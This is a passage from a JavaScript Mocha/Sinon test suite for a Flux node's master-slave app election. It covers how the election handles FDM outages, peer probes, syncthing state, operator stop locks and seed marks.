      // every app directory has its volume mounted unless a test says otherwise
      sinon.stub(volumeService, 'isPathMounted').resolves(true);
      globalState = require('../../ZelBack/src/services/utils/globalState');
      globalState.masterSlaveAppsRunning = false;
      // the syncthing monitor's first-run mount-safety is assumed complete for the
      // election tests; a dedicated test below covers the not-complete skip
      globalState.syncthingAppsFirstRun = false;
      // the election reads the held apps and the receive-only cache off the
      // real module, so state left by a prior test must not leak into this one
      globalState.receiveOnlySyncthingAppsCache.clear();
      operationRegistry.clear();

      // Setup stubs
      const serviceHelper = require('../../ZelBack/src/services/serviceHelper');
      serviceHelperStub = sinon.stub(serviceHelper, 'axiosGet');
      // Every peer predates the identity endpoint unless a test says otherwise,
      // which is the one verdict the election treats as it treated every peer
      // before identities existed.
      sinon.stub(peerIdentityService, 'verifyPeer')
        .resolves({ verdict: peerIdentityService.IdentityVerdict.UNVERIFIABLE, reason: 'answered 404' });
      sinon.stub(peerIdentityService, 'askSigned').resolves({
        verdict: peerIdentityService.IdentityVerdict.UNVERIFIABLE, status: 404, data: null, mayReadUnsigned: true,
      });

      // a wait inside a pass ends at once unless a test says otherwise
      serviceHelperDelayStub = sinon.stub(serviceHelper, 'delay').resolves();

      const fluxNetworkHelper = require('../../ZelBack/src/services/fluxNetworkHelper');
      fluxNetworkHelperStub = sinon.stub(fluxNetworkHelper, 'getLocalSocketAddress');
      // the address a pass reads its location rows against: the one it was given
      ownAddressStub = sinon.stub(fluxNetworkHelper, 'withSteadyOwnAddress')
        .callsFake(async (read) => read(await fluxNetworkHelperStub.lastCall.returnValue));

      const registryManager = require('../../ZelBack/src/services/appDatabase/registryManager');
      registryManagerStub = sinon.stub(registryManager, 'appLocation');
      // default: no node has moved, so FDM's IP is the app's holder there, at its
      // own port
      primaryAddressStub = sinon.stub(registryManager, 'primaryAddressOf').callsFake(async (appName, ip) => {
        const atIp = ((await registryManagerStub(appName)) || []).filter((location) => location.ip.split(':')[0] === ip.split(':')[0]);
        return atIp.length === 1 ? atIp[0].ip : ip;
      });
      // default: no node has announced a shutdown
      shuttingDownNodesStub = sinon.stub(registryManager, 'shuttingDownNodes').resolves([]);

      const dockerService = require('../../ZelBack/src/services/dockerService');
      dockerServiceStub = sinon.stub(dockerService, 'getAppIdentifier');

      const syncthingService = require('../../ZelBack/src/services/syncthingService');
      syncthingServiceStub = sinon.stub(syncthingService, 'getConfigFolders');
      sinon.stub(syncthingService, 'getHealth').resolves({ status: 'OK' });

      // Stub decryptEnterpriseApps to return apps as-is
      const appQueryService = require('../../ZelBack/src/services/appQuery/appQueryService');
      sinon.stub(appQueryService, 'decryptEnterpriseApps').callsFake((apps) => Promise.resolve({ readable: apps, unreadable: [], inPlace: apps }));

      // Stub database connection to prevent actual DB access
      sinon.stub(dbHelper, 'databaseConnection').returns({
        db: () => ({}),
      });
      sinon.stub(dbHelper, 'findOneInDatabase').resolves(null);

      // The peer probe hits /apps/heldcomponents and /apps/listrunningapps on the
      // other nodes in the location list. Unstubbed these become real network
      // calls with a 10s ceiling each, so every election test would hang on
      // unroutable fixture IPs. Default to unreachable, which the probe treats as
      // UNKNOWN and will not start beside - so a test that expects a start must
      // say what its peers answer.
      axiosGetStub = sinon.stub(axios, 'get').rejects(new Error('peer unreachable (test default)'));
      // default: no container runs here
      dockerActualStub = sinon.stub(appReconciler, 'dockerActual')
        .resolves({ reachable: true, indeterminate: false, exists: true, running: false });

      // The evidence half: this node's own syncthing view of a silent peer, and
      // whether this node can still see the fleet. Defaults are the ignorant node
      // (no device ever resolved) on a healthy fleet, so a test that wants a
      // silence acted on has to supply the evidence for it.
      const syncthingServiceModule = require('../../ZelBack/src/services/syncthingService');
      syncthingCompletionStub = sinon.stub(syncthingServiceModule, 'getDbCompletion').resolves(null);
      syncthingDevicesStub = sinon.stub(syncthingServiceModule, 'getConfigDevices').resolves([]);
      // default: this node's syncthing has never been connected to any peer
      syncthingDeviceStatsStub = sinon.stub(syncthingServiceModule, 'getDeviceStats').resolves({});
      // this node's syncthing started before any connection the tests close
      syncthingStatusStub = sinon.stub(syncthingServiceModule, 'getSystemStatus').resolves({ startTime: '2026-09-25T13:00:00Z' });
      globalState.syncthingDevicesIDCache.clear();
      const fluxCommunication = require('../../ZelBack/src/services/fluxCommunication');
      sinon.stub(fluxCommunication, 'peerResponsiveness').returns({ responding: 4, total: 4 });
    });

    it('takes no action while the node is shutting down', async () => {
      const shutdown = sinon.stub(globalState, 'shutdownInProgress').get(() => true);
      const installedApps = sinon.stub().resolves({ status: 'success', data: [] });

      try {
        await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);
      } finally {
        shutdown.restore();
      }

      expect(installedApps.called).to.be.false;
    });

    it('skips the whole cycle until the syncthing first-run mount-safety has completed', async () => {
      globalState.syncthingAppsFirstRun = true; // syncthing monitor first run not done yet
      const installedApps = sinon.stub().resolves({ status: 'success', data: [] });

      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );

      // guard returns before any election work, so installed apps are never read
      expect(installedApps.called).to.be.false;
    });

    // The hold goes through the real primitive and the election reads the held
    // apps off globalState itself: these cover the wiring, not a parameter.
    it('should skip apps in backup progress', async () => {
      const appName = 'testapp';
      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 3,
            containerData: 'g:/data',
          },
        ],
      });

      // Mock FDM to return no errors
      serviceHelperStub.resolves(fdmNoPrimary());

      expect(operationRegistry.acquire(appName, 'backup', 'test')).to.be.a('string');
      try {
        await advancedWorkflows.masterSlaveApps(
          globalState,
          installedApps,
          https,
        );

        // Function should have been called to get installed apps
        expect(installedApps.called).to.be.true;
        // But FDM should not be queried since app is skipped
        expect(serviceHelperStub.called).to.be.false;
      } finally {
        operationRegistry.clear();
      }
    });

    it('should skip apps in restore progress', async () => {
      const appName = 'testapp';
      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 3,
            containerData: 'g:/data',
          },
        ],
      });

      serviceHelperStub.resolves(fdmNoPrimary());

      expect(operationRegistry.acquire(appName, 'restore', 'test')).to.be.a('string');
      try {
        await advancedWorkflows.masterSlaveApps(
          globalState,
          installedApps,
          https,
        );

        expect(installedApps.called).to.be.true;
        expect(serviceHelperStub.called).to.be.false;
      } finally {
        operationRegistry.clear();
      }
    });

    // Electing an app sets its folder's type - sending on a primary, receive-only on
    // a standby - and the reconciler starts none of its components while it is held.
    // Each hold is checked beside the same app unheld, which the election does decide.
    describe('an app the node holds back from election', () => {
      const appName = 'testapp';
      const runPass = async () => {
        const installedApps = sinon.stub().resolves({
          status: 'success',
          data: [{ name: appName, version: 3, containerData: 'g:/data' }],
        });
        serviceHelperStub.resolves(fdmNoPrimary());
        await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);
      };

      it('decides the app when nothing holds it', async () => {
        const count = sinon.stub(fluxEventBus, 'count');
        await runPass();
        sinon.assert.calledWith(count, 'masterSlave:decision', sinon.match.string, 'evaluated');
      });

      ['install', 'redeploy'].forEach((type) => {
        it(`passes over an app a ${type} holds, and decides another app in the same pass`, async () => {
          const count = sinon.stub(fluxEventBus, 'count');
          const installedApps = sinon.stub().resolves({
            status: 'success',
            data: [
              { name: appName, version: 3, containerData: 'g:/data' },
              { name: 'otherapp', version: 3, containerData: 'g:/data' },
            ],
          });
          serviceHelperStub.resolves(fdmNoPrimary());
          const lease = operationRegistry.acquire(appName, type, 'test');

          try {
            await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);
          } finally {
            operationRegistry.release(appName, lease);
          }

          sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'skippedBusy');
          sinon.assert.neverCalledWith(count, 'masterSlave:decision', sinon.match(appName), 'evaluated');
          sinon.assert.calledWith(count, 'masterSlave:decision', sinon.match('otherapp'), 'evaluated');
        });
      });

      it('passes over an app an operation took and released after the pass began, asking nothing about it', async () => {
        const installedApps = sinon.stub().callsFake(async () => {
          operationRegistry.release(appName, operationRegistry.acquire(appName, 'redeploy', 'test'));
          return { status: 'success', data: [{ name: appName, version: 3, containerData: 'g:/data' }] };
        });
        serviceHelperStub.resolves(fdmNoPrimary());
        const asksBefore = serviceHelperStub.callCount;

        await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);

        expect(serviceHelperStub.callCount - asksBefore, 'requests made to decide the app').to.equal(0);
      });

      it('passes over an app whose operation, running when the pass began, ended during it', async () => {
        const redeploy = operationRegistry.acquire(appName, 'redeploy', 'test');
        const installedApps = sinon.stub().callsFake(async () => {
          operationRegistry.release(appName, redeploy);
          return { status: 'success', data: [{ name: appName, version: 3, containerData: 'g:/data' }] };
        });
        serviceHelperStub.resolves(fdmNoPrimary());
        const asksBefore = serviceHelperStub.callCount;

        await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);

        expect(serviceHelperStub.callCount - asksBefore, 'requests made to decide the app').to.equal(0);
      });

      it('leaves an app whose removal is pending undecided', async () => {
        const count = sinon.stub(fluxEventBus, 'count');
        globalState.departingApps.enter(appName);
        try {
          await runPass();
        } finally {
          globalState.departingApps.leave(appName);
        }
        sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'skippedDeparting');
        sinon.assert.neverCalledWith(count, 'masterSlave:decision', sinon.match.string, 'evaluated');
        expect(serviceHelperStub.called, 'FDM was asked about an app the election leaves alone').to.be.false;
      });

      it('leaves an app owed its mount check since start undecided, and decides another app in the same pass', async () => {
        const count = sinon.stub(fluxEventBus, 'count');
        const installedApps = sinon.stub().resolves({
          status: 'success',
          data: [
            { name: appName, version: 8, compose: [{ name: 'web', containerData: '/web' }, { name: 'data', containerData: 'g:/data' }] },
            { name: 'otherapp', version: 3, containerData: 'g:/data' },
          ],
        });
        serviceHelperStub.resolves(fdmNoPrimary());
        dockerServiceStub.callsFake((name) => `flux${name}`);
        mountCheckOwed.owe([`fluxweb_${appName}`]);
        try {
          await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);
        } finally {
          mountCheckOwed.settle(`fluxweb_${appName}`);
        }
        sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'skippedMountCheckOwed');
        sinon.assert.neverCalledWith(count, 'masterSlave:decision', sinon.match(appName), 'evaluated');
        sinon.assert.calledWith(count, 'masterSlave:decision', sinon.match('otherapp'), 'evaluated');
      });

      it('decides an app once its mount check has its outcome', async () => {
        const count = sinon.stub(fluxEventBus, 'count');
        dockerServiceStub.callsFake((name) => `flux${name}`);
        mountCheckOwed.owe([`flux${appName}`]);
        mountCheckOwed.settle(`flux${appName}`);
        await runPass();
        sinon.assert.calledWith(count, 'masterSlave:decision', sinon.match.string, 'evaluated');
      });

      it('leaves an app boot has not yet confirmed it holds undecided', async () => {
        const count = sinon.stub(fluxEventBus, 'count');
        globalState.unconfirmedApps.set(appName, Symbol(appName));
        try {
          await runPass();
        } finally {
          globalState.unconfirmedApps.delete(appName);
        }
        sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'skippedUnconfirmed');
        sinon.assert.neverCalledWith(count, 'masterSlave:decision', sinon.match.string, 'evaluated');
        expect(serviceHelperStub.called, 'FDM was asked about an app the election leaves alone').to.be.false;
      });
    });

    // Shared fixture for the recovery tests below: a v3 g: app with this node in
    // the location list. `peers` are the other nodes, in election order.
    // `selfRunningSince` places this node in the election order; `receiveOnlyCache`
    // lets a test seed the syncthing state machine's per-app cache and inspect it
    // afterwards. Both default to the plain index-0 fixture.
    const electionFixture = (appName, peers = [], options = {}) => {
      const {
        selfRunningSince = '2026-01-01T00:00:00.000Z',
        receiveOnlyCache = new Map(),
        // A v4+ spec elects on `<component>_<app>`, a v3 one on the bare app
        // name. Both forms have to be reachable here: the election writes one
        // and isElectedPrimaryHere matches the other back.
        componentName = null,
      } = options;
      const identifier = componentName ? `${componentName}_${appName}` : appName;
      // Mirror getAppIdentifier: a name that is neither zel- nor flux-prefixed gets
      // `flux`. The container names peers report are this exact string, and the
      // election compares whole names, so a stand-in value would not match.
      const appId = `flux${identifier}`;
      dockerServiceStub.returns(appId);
      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [componentName
          ? { name: appName, version: 8, compose: [{ name: componentName, containerData: 'g:/syncdata' }] }
          : { name: appName, version: 3, containerData: 'g:/syncdata' }],
      });
      // Entries land in the real globalState cache - the election reads it off
      // the module, not off a parameter. The entry OBJECTS are shared between
      // the test's own map and the global one, so a test that inspects (or
      // mutates) its map afterwards still meets production's in-place writes.
      receiveOnlyCache.forEach((value, key) => globalState.receiveOnlySyncthingAppsCache.set(key, value));
      if (!globalState.receiveOnlySyncthingAppsCache.has(appId)) globalState.receiveOnlySyncthingAppsCache.set(appId, { restarted: true });
      fluxNetworkHelperStub.resolves('192.168.1.5:16127');
      // Election order is runningSince ascending, with ip only as a tiebreak. Give
      // explicit, distinct timestamps so this node's index rests on the primary key
      // rather than on how two IPs happen to sort as strings. Peers are one minute
      // apart from 00:01, so a selfRunningSince between two of them puts this node
      // between those peers - the only arrangement with a peer ABOVE us.
      registryManagerStub.resolves([
        { name: appName, ip: '192.168.1.5:16127', runningSince: selfRunningSince },
        ...peers.map((ip, n) => ({ name: appName, ip, runningSince: `2026-01-01T00:0${n + 1}:00.000Z` })),
      ]);
      syncthingServiceStub.resolves({
        status: 'success',
        data: [{ path: `/root/.flux/ZelApps/${appId}`, type: 'sendreceive' }],
      });

      return async () => {
        await advancedWorkflows.masterSlaveApps(
          globalState, installedApps, https,
        );
      };
    };

    // The probe asks /apps/heldcomponents first and only falls back to
    // /apps/listrunningapps when a peer cannot serve it, so a stub has to answer
    // per URL. `held: null` is a peer too old to know the endpoint.
    // A node too old for /apps/heldcomponents replies 404, and axios carries that
    // reply on error.response. A bare rejection is what an UNREACHABLE node looks
    // like, and the two must not be interchangeable here: one is a peer answering
    // the old way, the other is a peer that cannot be ruled out at all.
    const peerAnswers = ({ held = null, running = [] }) => (url) => {
      if (url.includes('/apps/heldcomponents')) {
        return held === null
          ? Promise.reject(Object.assign(new Error('Request failed with status code 404'), { response: { status: 404 } }))
          : Promise.resolve({ data: { data: held } });
      }
      return Promise.resolve({ data: { data: running } });
    };

    // This node's own syncthing view of a peer's device, which is what a silence is
    // judged on. 'valid' is a live connection; any other state is a closed one if
    // the connection was ever up, and no answer if it never was; and leaving the
    // device out of the cache entirely is the third answer - this node never
    // resolved the peer and cannot say.
    const peerSyncthingSays = (peerSocketAddr, remoteState, { everConnected = true } = {}) => {
      globalState.syncthingDevicesIDCache.set(peerSocketAddr, `DEVICE-${peerSocketAddr}`);
      syncthingCompletionStub.resolves({ remoteState });
      syncthingDeviceStatsStub.resolves(everConnected
        ? { [`DEVICE-${peerSocketAddr}`]: { lastSeen: '2026-09-25T14:00:00Z' } }
        : { [`DEVICE-${peerSocketAddr}`]: { lastSeen: '1970-01-01T00:00:00Z' } });
    };

    const linesMatching = (logInfo, needle) => logInfo.getCalls()
      .map((call) => String(call.args[0]))
      .filter((msg) => msg.includes(needle));

    // FDM has three answers, not two: it names a primary, it says this app has
    // none yet, or it does not answer at all. The first two arrive alike as a
    // null ip and only fdmOk separates the third from them. Reading silence as
    // "no primary yet" is how a node that has lost FDM entirely walks into
    // promoting itself onto a volume whose primary it simply cannot see.
    describe('the three answers FDM can give', () => {
      // No response object at all - a refused connection or a timeout, which is
      // what an FDM outage looks like from the node.
      const fdmUnreachable = () => new Error('connect ECONNREFUSED 10.0.0.1:16130');
      const fdmHttpError = (status) => Object.assign(
        new Error(`Request failed with status code ${status}`),
        { response: { status } },
      );

      it('stands down when no region answers, instead of reading silence as "no primary"', async () => {
        const appName = 'fdmsilentapp';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const logWarn = sinon.stub(log, 'warn');
        sinon.stub(log, 'error');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        serviceHelperStub.rejects(fdmUnreachable());
        axiosGetStub.resetBehavior();
        // No peer holds it either, so nothing else in the pass is keeping this
        // node down - a stand-down here can only be the unanswered FDM.
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(serviceHelperStub.callCount).to.equal(3); // every region tried first
        expect(linesMatching(logWarn, 'All FDM services failed')).to.have.lengthOf(1);
        // the two readings that must never be conflated, and the act that follows
        expect(linesMatching(logInfo, 'has currently no primary set')).to.have.lengthOf(0);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });

      it('does not take a 503 for an answer - FDM reporting itself as starting up has named nothing', async () => {
        const appName = 'fdm503app';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const logWarn = sinon.stub(log, 'warn');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        serviceHelperStub.rejects(fdmHttpError(503));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(linesMatching(logWarn, 'All FDM services failed')).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });

      it('treats a 404 from every region as an answer, so an app FDM holds no record of still elects', async () => {
        // The first primary of a newly deployed g: app is chosen while FDM has
        // never heard of the app. Standing down on a 404 would leave it without a
        // primary for as long as FDM had no row for it - a deadlock, not a guard.
        const appName = 'fdm404app';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const logWarn = sinon.stub(log, 'warn');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        serviceHelperStub.rejects(fdmHttpError(404));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(linesMatching(logWarn, 'All FDM services failed')).to.have.lengthOf(0);
        expect(linesMatching(logInfo, 'has currently no primary set')).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      it('needs only one region to answer, so losing two of the three does not stand the election down', async () => {
        // fdmOk asks whether ANY region gave a verdict. Requiring all three would
        // stand every g: app down on the routine failure of a single region.
        const appName = 'fdmpartialapp';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const logWarn = sinon.stub(log, 'warn');
        sinon.stub(log, 'error');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        serviceHelperStub.onCall(0).rejects(fdmUnreachable());
        serviceHelperStub.onCall(1).rejects(fdmUnreachable());
        serviceHelperStub.onCall(2).resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(serviceHelperStub.callCount).to.equal(3);
        expect(linesMatching(logWarn, 'All FDM services failed')).to.have.lengthOf(0);
        expect(linesMatching(logInfo, 'has currently no primary set')).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });
    });

    it('announces the exclusion once when a g: component is operator-stopped, not every cycle', async () => {
      const appName = 'opstoppedapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(LOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName);

      await runPass();

      // positive proof the skip branch is what ran: election never reached FDM
      expect(serviceHelperStub.called).to.be.false;
      expect(linesMatching(logInfo, 'operator-stopped')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'operator-stopped')[0]).to.include(appName);

      // a second 30s cycle must NOT repeat it - the latch is what makes the line
      // affordable at election cadence
      await runPass();
      expect(linesMatching(logInfo, 'operator-stopped')).to.have.lengthOf(1);
    });

    it('excludes a component whose stop lock cannot be read, and elects nothing for it', async () => {
      const appName = 'unreadlockapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').rejects(new Error('connection timed out'));
      const logWarn = sinon.stub(log, 'warn');
      const runPass = electionFixture(appName);

      await runPass();

      expect(serviceHelperStub.called, 'the election went on to FDM with an unread lock').to.be.false;
      expect(linesMatching(logWarn, 'stop lock could not be read')).to.have.lengthOf(1);
    });

    it('announces again after the operator lock is lifted and re-applied', async () => {
      const appName = 'relockapp';
      const operatorStopped = sinon.stub(appsRuntimeState, 'operatorStopState');
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName);
      serviceHelperStub.resolves(fdmNoPrimary());

      operatorStopped.resetBehavior();
      operatorStopped.resolves(LOCKED);
      await runPass();
      expect(linesMatching(logInfo, 'operator-stopped')).to.have.lengthOf(1);

      // operator starts it again - the latch must clear
      operatorStopped.resetBehavior();
      operatorStopped.resolves(UNLOCKED);
      await runPass();
      expect(linesMatching(logInfo, 'operator-stopped')).to.have.lengthOf(1);

      // and a fresh stop must be announced rather than swallowed by a stale latch
      operatorStopped.resetBehavior();
      operatorStopped.resolves(LOCKED);
      await runPass();
      expect(linesMatching(logInfo, 'operator-stopped')).to.have.lengthOf(2);
    });

    // A node that decided to seed a folder publishes that, and every holder
    // reaching its own cold start stands aside for it. Once the election runs
    // the folder's component on another node, this one will not seed.
    describe('this node\'s mark that it seeds the folder', () => {
      const PEER = '192.168.1.90:16127';
      let promote;

      beforeEach(() => {
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        promote = sinon.stub(primaryRole, 'promote').returns(true);
        sinon.stub(primaryRole, 'holdAsStandby').resolves();
        sinon.stub(primaryRole, 'standDown').returns(false);
      });

      const decided = (appName) => globalState.seedMarks.set(`flux${appName}`, { stage: 'decided', bytes: 0, newestModified: 0 });
      const mark = (appName) => globalState.seedMarks.get(`flux${appName}`);
      afterEach(() => globalState.seedMarks.clear());

      it('is withdrawn when FDM names another node its primary', async () => {
        const appName = 'seedfdmother';
        const runPass = electionFixture(appName, [PEER]);
        decided(appName);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });

        await runPass();

        expect(mark(appName)).to.equal(undefined);
      });

      it('is withdrawn when a peer holds the component', async () => {
        const appName = 'seedpeerholds';
        const runPass = electionFixture(appName, [PEER]);
        decided(appName);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));

        await runPass();

        sinon.assert.notCalled(promote);
        expect(mark(appName)).to.equal(undefined);
      });

      it('is withdrawn when the primary FDM last named has gone from FDM and still runs the component', async () => {
        const appName = 'seedpreviousruns';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
        await runPass();
        decided(appName);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));

        await runPass();

        expect(mark(appName)).to.equal(undefined);
      });

      it('stands while a peer cannot be ruled out, since the decision is still open', async () => {
        const appName = 'seedpeerunknown';
        const runPass = electionFixture(appName, [PEER]);
        decided(appName);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.rejects(new Error('connect ETIMEDOUT'));

        await runPass();

        sinon.assert.notCalled(promote);
        expect(mark(appName)?.stage).to.equal('decided');
      });

      it('stands while this node starts the component, whose folder sending clears it', async () => {
        const appName = 'seedstartshere';
        const runPass = electionFixture(appName, [PEER]);
        decided(appName);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnce(promote);
        expect(mark(appName)?.stage).to.equal('decided');
      });
    });

    // An owner start of a stopped g: component leaves the stop lock on - it is what
    // holds the component on this node - and the election lifts it once it has
    // decided: starting it here, or finding another node runs it. A pass that
    // cannot tell leaves it, and the next pass decides again.
    describe('an operator start the election decides', () => {
      const PEER = '192.168.1.90:16127';
      let releaseOperatorStart;
      let applyIntent;
      let publish;
      let promote;

      beforeEach(() => {
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(START_REQUESTED);
        releaseOperatorStart = sinon.stub(appsRuntimeState, 'releaseOperatorStart').resolves(true);
        applyIntent = sinon.stub(appReconciler, 'applyIntent').callsFake(async (id, mutate) => {
          await mutate();
          return true;
        });
        publish = sinon.stub(fluxEventBus, 'publish');
        // Begins a promotion as primaryRole does, so the component is held by it.
        promote = sinon.stub(primaryRole, 'promote').callsFake((identifier, appId) => {
          primaryRoleChanges.set(identifier, { state: 'promoting', appId });
          return true;
        });
        sinon.stub(primaryRole, 'holdAsStandby').resolves();
        sinon.stub(primaryRole, 'standDown').returns(false);
      });

      afterEach(() => {
        primaryRoleChanges.promotingIdentifiers().forEach((identifier) => primaryRoleChanges.end(identifier, primaryRoleChanges.get(identifier)));
      });

      const settled = () => publish.args.filter(([name]) => name === 'masterSlave:operatorStartSettled').map(([, data]) => data);

      it('decides the component rather than skipping it, and lifts the lock once the start has begun', async () => {
        const appName = 'opstartfree';
        const count = sinon.stub(fluxEventBus, 'count');
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnceWithExactly(promote, appName, `flux${appName}`);
        sinon.assert.calledOnceWithExactly(releaseOperatorStart, appName);
        // The start and the lift happen inside one hold of the slot the
        // operator's own writes go through, the promotion first.
        sinon.assert.calledOnce(applyIntent);
        expect(applyIntent.firstCall.args[0]).to.equal(appName);
        sinon.assert.callOrder(applyIntent, promote, releaseOperatorStart);
        expect(settled()).to.deep.equal([{ identifier: appName, outcome: 'it starts here' }]);
        sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'operatorStartPending');
        sinon.assert.neverCalledWith(count, 'masterSlave:decision', appName, 'operatorStopped');
      });

      it('lifts the lock when FDM names this node and it starts', async () => {
        const appName = 'opstartnamedhere';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.5'] } } });
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        sinon.assert.calledOnce(promote);
        sinon.assert.callOrder(promote, releaseOperatorStart);
        expect(settled()).to.deep.equal([{ identifier: appName, outcome: 'it starts here' }]);
      });

      // Every node the owner stopped the app on is started together; the one that
      // was its primary when it was stopped takes it back, whatever its place.
      describe('on the node that was its primary when it was stopped', () => {
        const BELOW_INDEX_0 = { selfRunningSince: '2026-01-01T00:02:00.000Z' };

        it('starts it at once, from below index 0, when no peer holds it', async () => {
          const appName = 'opstartresumes';
          appsRuntimeState.operatorStopState.resolves(START_REQUESTED_AS_PRIMARY);
          const count = sinon.stub(fluxEventBus, 'count');
          const runPass = electionFixture(appName, [PEER], BELOW_INDEX_0);
          serviceHelperStub.resolves(fdmNoPrimary());
          axiosGetStub.resetBehavior();
          axiosGetStub.callsFake(peerAnswers({ held: [] }));

          await runPass();

          sinon.assert.calledOnceWithExactly(promote, appName, `flux${appName}`);
          sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'primaryResumed');
          sinon.assert.neverCalledWith(count, 'masterSlave:decision', appName, 'staggerBooked');
          expect(settled()).to.deep.equal([{ identifier: appName, outcome: 'it starts here' }]);
        });

        it('waits for its turn instead on a node that was not', async () => {
          const appName = 'opstartwaitsturn';
          const count = sinon.stub(fluxEventBus, 'count');
          const runPass = electionFixture(appName, [PEER], BELOW_INDEX_0);
          serviceHelperStub.resolves(fdmNoPrimary());
          axiosGetStub.resetBehavior();
          axiosGetStub.callsFake(peerAnswers({ held: [] }));

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'staggerBooked');
          expect(settled()).to.deep.equal([]);
        });

        it('does not start it over a peer that holds it, and lifts its lock', async () => {
          const appName = 'opstartresumepeerholds';
          appsRuntimeState.operatorStopState.resolves(START_REQUESTED_AS_PRIMARY);
          const runPass = electionFixture(appName, [PEER], BELOW_INDEX_0);
          serviceHelperStub.resolves(fdmNoPrimary());
          axiosGetStub.resetBehavior();
          axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));

          await runPass();

          sinon.assert.notCalled(promote);
          expect(settled()).to.deep.equal([{ identifier: appName, outcome: 'a peer holds it' }]);
        });

        it('keeps the lock and starts nothing while a peer cannot be ruled out', async () => {
          const appName = 'opstartresumeunknown';
          appsRuntimeState.operatorStopState.resolves(START_REQUESTED_AS_PRIMARY);
          const runPass = electionFixture(appName, [PEER], BELOW_INDEX_0);
          serviceHelperStub.resolves(fdmNoPrimary());
          axiosGetStub.resetBehavior();
          axiosGetStub.rejects(new Error('connect ETIMEDOUT'));

          await runPass();

          sinon.assert.notCalled(promote);
          sinon.assert.notCalled(releaseOperatorStart);
          expect(settled()).to.deep.equal([]);
        });
      });

      it('lifts the lock without starting when a peer holds it', async () => {
        const appName = 'opstartpeerruns';
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));

        await runPass();

        sinon.assert.notCalled(promote);
        sinon.assert.calledOnceWithExactly(releaseOperatorStart, appName);
        sinon.assert.calledOnce(applyIntent);
        expect(applyIntent.firstCall.args[0], 'lifted through the slot the operator writes through').to.equal(appName);
        sinon.assert.callOrder(applyIntent, releaseOperatorStart);
        expect(settled()).to.deep.equal([{ identifier: appName, outcome: 'a peer holds it' }]);
      });

      it('announces nothing when a peer holds it and the lock was not lifted', async () => {
        const appName = 'opstartpeerrunsrestopped';
        releaseOperatorStart.resolves(false);
        const runPass = electionFixture(appName, [PEER]);
